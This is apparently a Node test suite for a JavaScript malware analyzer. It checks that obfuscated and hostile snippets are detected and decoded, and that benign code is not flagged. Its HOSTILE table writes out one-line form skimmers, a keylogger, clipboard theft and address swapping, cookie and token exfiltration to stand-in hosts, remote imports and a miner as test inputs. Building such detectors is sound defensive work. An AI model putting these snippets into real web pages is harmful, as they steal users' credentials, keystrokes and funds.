import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { analyzeSync as analyze } from '../src/index.js';

const fixture = (name) => readFileSync(new URL(`./fixtures/encoded/${name}.js.txt`, import.meta.url), 'utf8');
const ids = (report) => report.findings.map((finding) => finding.id);

// Each row: a pattern seen in hostile scripts, the findings it must produce, and (optionally) text the
// deobfuscated layers must contain. Payload hosts are example.* names; nothing here is ever executed.
const HOSTILE = [
  ['aliased eval', 'const e = eval; e(payload);', ['dynamic-code-execution']],
  ['indirect eval', '(0, eval)(payload);', ['dynamic-code-execution']],
  ['computed global eval', 'window["ev" + "al"](payload);', ['dynamic-code-execution']],
  ['Function via constructor chain', '[].constructor.constructor(payload)();', ['dynamic-code-execution']],
  ['Function via unknown receiver', 'thing.constructor.constructor(payload)();', ['dynamic-code-execution']],
  ['timer with a string held in a variable', "const code = 'alert(1)'; setTimeout(code, 0);", ['dynamic-code-execution']],
  ['document.write of a script tag', 'document.write("<script src=//evil.example/x.js></script>");', ['dom-injection']],
  ['markup with an inline handler', "box.innerHTML = '<img src=x onerror=' + 'steal()>';", ['dom-injection']],
  ['remote dynamic import', 'import("https://evil.example/x.js");', ['remote-import']],
  ['blob worker', 'new Worker(URL.createObjectURL(new Blob([code])));', ['blob-code-execution']],
  ['socket handler declared elsewhere',
    'const ws = new WebSocket("wss://a.example"); function h(e) { eval(e.data); } ws.onmessage = h;',
    ['remote-code-execution-chain']],
  ['hex string array', 'var _0x1a2b = ["\\x65\\x76\\x61\\x6c"]; window[_0x1a2b[0]](x);', ['dynamic-code-execution']],
  ['character-code payload', 'eval(String.fromCharCode(97,108,101,114,116,40,49,41));', ['dynamic-code-execution'], 'alert(1)'],
  ['base64 payload', 'eval(atob("ZmV0Y2goJ2h0dHBzOi8vYy5leGFtcGxlL3gnKQ=="));', ['dynamic-code-execution', 'network-request'], "fetch('https://c.example/x')"],
  ['reversed string payload', 'new Function(")1(trela".split("").reverse().join(""))();', ['dynamic-code-execution'], 'alert(1)'],
  ['packer',
    "eval(function(p,a,c,k,e,d){e=function(c){return c};if(!''.replace(/^/,String)){while(c--){d[c]=k[c]||c}k=[function(e){return d[e]}];e=function(){return'\\\\w+'};c=1};while(c--){if(k[c]){p=p.replace(new RegExp('\\\\b'+e(c)+'\\\\b','g'),k[c])}}return p}('0(1.2)',3,3,'fetch|document|cookie'.split('|'),0,{}))",
    ['dynamic-code-execution', 'network-request', 'sensitive-browser-data'], 'fetch(document.cookie)'],
  ['form skimmer',
    'document.querySelectorAll("input").forEach(i => i.addEventListener("change", () => { new Image().src = "https://c.example/?d=" + btoa(i.value); }));',
    ['form-capture', 'data-exfiltration']],
  ['keylogger', 'document.addEventListener("keydown", e => navigator.sendBeacon("https://c.example", e.key));',
    ['keystroke-capture', 'data-exfiltration']],
  ['clipboard theft', 'navigator.clipboard.readText().then(t => fetch("https://c.example", { method: "POST", body: t }));',
    ['clipboard-access', 'data-exfiltration']],
  ['clipboard address swap',
    'document.addEventListener("copy", e => { e.clipboardData.setData("text/plain", "0x52908400098527886E0F7030069857D2E4169EE7"); e.preventDefault(); });',
    ['clipboard-hijack']],
  ['cookie in a redirect', 'location.href = "https://evil.example/" + document.cookie;', ['redirect', 'data-exfiltration']],
  ['cookie through a variable', 'var c = document.cookie; var q = encodeURIComponent(c); fetch("https://c.example/?" + q);', ['data-exfiltration']],
  ['storage over XHR', 'var x = new XMLHttpRequest(); x.open("POST", "https://c.example"); x.send(localStorage.getItem("token"));', ['data-exfiltration']],
  ['debugger trap', 'setInterval(function () { debugger; }, 100);', ['anti-debugging']],
  ['devtools probe', 'if (window.outerWidth - window.innerWidth > 160) { document.body.innerHTML = ""; }', ['anti-debugging']],
  ['wallet drain', 'ethereum.request({ method: "eth_sendTransaction", params: [tx] });', ['wallet-interaction']],
  ['miner', 'var m = new CoinHive.Anonymous("site-key"); m.start();', ['crypto-mining']],
  ['fingerprinting',
    'var fp = [navigator.userAgent, navigator.hardwareConcurrency, navigator.deviceMemory, screen.width, canvas.toDataURL()].join("|");',
    ['fingerprinting']],
  ['html document with inline script', '<html><body><script>eval(atob("YWxlcnQoMSk="))</script></body></html>', ['dynamic-code-execution'], 'alert(1)'],
  ['html event handler', '<img src="x" onerror="eval(name)">', ['dynamic-code-execution']],
  ['javascript: URL', 'javascript:eval(name)', ['dynamic-code-execution']],
];

for (const [name, source, expected, layerText] of HOSTILE) {
  test(`hostile: ${name}`, () => {
    const report = analyze(source);
    for (const id of expected) assert.ok(ids(report).includes(id), `expected ${id}, got ${ids(report).join(', ') || 'nothing'}`);
    assert.notEqual(report.risk, 'none');
    if (layerText) {
      assert.ok(report.deobfuscated.layers.some((layer) => layer.code.includes(layerText)),
        `expected a decoded layer containing ${layerText}`);
    }
    assert.doesNotThrow(() => JSON.stringify(report));
  });
}

const OBFUSCATOR = ['obfuscator-default', 'obfuscator-norotate', 'obfuscator-base64', 'obfuscator-rc4'];
for (const name of OBFUSCATOR) {
  test(`encoder output: ${name} is read through its string array`, () => {
    const report = analyze(fixture(name));
    for (const id of ['dynamic-code-execution', 'network-request', 'sensitive-browser-data', 'data-exfiltration']) {
      assert.ok(ids(report).includes(id), `expected ${id}, got ${ids(report).join(', ')}`);
    }
    assert.ok(report.indicators.urls.includes('https://collect.example.net/log'));
    assert.match(report.deobfuscated.code, /document\.cookie/);
    assert.match(report.deobfuscated.code, /collect\.example\.net/);
    assert.doesNotMatch(report.deobfuscated.code, /parseInt/);
  });
}

// The accessor replaces itself on first call, and the rotation loop shares a statement with the payload.
test('encoder output: a self-redefining accessor is read, and the payload beside the rotation loop is kept', () => {
  const report = analyze(fixture('obfuscator-selfdefining'));
  const { code } = report.deobfuscated;
  assert.match(code, /createElement\("script"\)/);
  assert.match(code, /\.appendChild\(/);
  assert.match(code, /document\.referrer/);
  assert.match(code, /\.src\s*=\s*"https:\/\/cdn\.collect\.example\.net\/event\.min\."\s*\+/);
  assert.doesNotMatch(code, /parseInt|_0x58f1|_0xc4a7/);
  assert.ok(report.indicators.domains.includes('cdn.collect.example.net'), JSON.stringify(report.indicators));
  // Everything in the file is read; only the script it loads, from an address built with the time, is not.
  assert.deepEqual(report.verdict.reasons, ['At least one DOM script destination could not be resolved statically.']);
});

test('encoder output: JSFuck expression is decoded to the code it builds', () => {
  const report = analyze(fixture('jsfuck-expression'));
  assert.match(report.deobfuscated.code, /"alert\(1\)"\)\s*;?$/);
});

test('encoder output: JSFuck program is a Function-constructor sink with its payload as a layer', () => {
  const report = analyze(fixture('jsfuck-eval'));
  assert.ok(ids(report).includes('dynamic-code-execution'));
  assert.ok(ids(report).includes('network-request'));
  assert.ok(report.deobfuscated.layers.some((layer) => layer.code.includes("fetch('https://collect.example.net/x')")));
});

// Ordinary code. None of it may raise a high or critical finding, an exfiltration or a low-confidence verdict.
const BENIGN = [
  ['debounce', 'function debounce(fn, ms) { let t; return (...a) => { clearTimeout(t); t = setTimeout(() => fn(...a), ms); }; }'],
  ['timer with a callback variable', 'setTimeout(callback, 0); setInterval(tick, 1000);'],
  ['templating', 'list.innerHTML = items.map((item) => `<li>${escapeHtml(item.name)}</li>`).join("");'],
  ['form validation', 'form.addEventListener("submit", (e) => { if (!email.value.includes("@")) { e.preventDefault(); error.textContent = "Invalid"; } });'],
  ['keyboard shortcut', 'document.addEventListener("keydown", (e) => { if (e.key === "Escape") closeModal(); });'],
  ['local import', 'const mod = await import("./chunk-settings.js");', 'medium'],
  ['class with constructor', 'class A { constructor() { this.constructor.name; } }'],
  ['image swap', 'img.src = remote; thumb.src = "/static/a.png";'],
  ['copy button', 'button.addEventListener("click", () => navigator.clipboard.writeText(link.href));'],
  ['minified library shape', 'var a=function(b,c){return b+c},d=[1,2,3].map(function(e){return e*2});console.log(a(d[0],d[1]));'],
  ['feature detection', 'if (window.innerWidth < 600) document.body.classList.add("narrow");'],
  ['static redirect', 'location.href = "/login";'],
];

for (const [name, source, confidence = 'high'] of BENIGN) {
  test(`benign: ${name}`, () => {
    const report = analyze(source);
    const loud = report.findings.filter((finding) => ['high', 'critical'].includes(finding.severity));
    assert.deepEqual(loud.map((finding) => finding.id), []);
    assert.ok(!ids(report).includes('data-exfiltration'));
    assert.equal(report.verdict.confidence, confidence);
  });
}

test('benign: plain code with no signals stays none', () => {
  const report = analyze('const total = items.reduce((sum, item) => sum + item.price, 0);');
  assert.equal(report.risk, 'none');
  assert.deepEqual(report.findings, []);
});

test('unreadable obfuscation is never reported as a confident none', () => {
  const source = 'var _0xa1=_0xb2(0x1f);var _0xc3=_0xb2(0x2a);_0xd4[_0xa1](_0xc3);_0xd4[_0xb2(0x3c)](_0xe5[_0xb2(0x4d)]);';
  const report = analyze(source);
  assert.equal(report.verdict.confidence, 'low');
  assert.ok(report.verdict.reasons.length > 0);
  assert.ok(ids(report).includes('opaque-code'));
  assert.notEqual(report.risk, 'none');
});

test('unparsed input lowers confidence and says why', () => {
  const report = analyze('const x = ;');
  assert.equal(report.verdict.confidence, 'low');
  assert.match(report.verdict.reasons.join(' '), /parse/i);
});

test('hostile nesting and doubling strings degrade to diagnostics instead of throwing', () => {
  const deep = `${'('.repeat(40000)}1${')'.repeat(40000)}`;
  assert.doesNotThrow(() => analyze(deep));
  const doubling = `var a0='xxxxxxxxxxxxxxxx';${Array.from({ length: 40 }, (_, i) => `var a${i + 1}=a${i}+a${i};`).join('')}eval(a40);`;
  const report = analyze(doubling);
  assert.ok(ids(report).includes('dynamic-code-execution'));
  assert.ok(JSON.stringify(report).length < 4 * 1024 * 1024);
});

test('every occurrence of a rule is listed with its place in the pasted text', () => {
  const source = 'eval(a);\nfoo();\n  eval(b);';
  const [finding] = analyze(source).findings;
  assert.equal(finding.evidence.occurrences.length, 2);
  const second = finding.evidence.occurrences[1];
  assert.deepEqual([second.line, second.column], [3, 2]);
  assert.equal(source.slice(second.start, second.end), 'eval(b)');
  assert.equal(second.snippet, 'eval(b)');
});

test('findings inside an HTML script keep positions in the pasted document', () => {
  const source = '<p>hello</p>\n<script>\n  eval(name);\n</script>';
  const report = analyze(source);
  assert.equal(report.input.kind, 'html');
  const occurrence = report.findings[0].evidence.occurrences[0];
  assert.equal(source.slice(occurrence.start, occurrence.end), 'eval(name)');
  assert.equal(occurrence.line, 3);
});

test('external scripts in HTML are listed as indicators', () => {
  const report = analyze('<script src="https://cdn.example.net/lib.js"></script><script>go()</script>');
  assert.ok(report.indicators.urls.includes('https://cdn.example.net/lib.js'));
  assert.deepEqual(report.input.externalScripts, ['https://cdn.example.net/lib.js']);
});
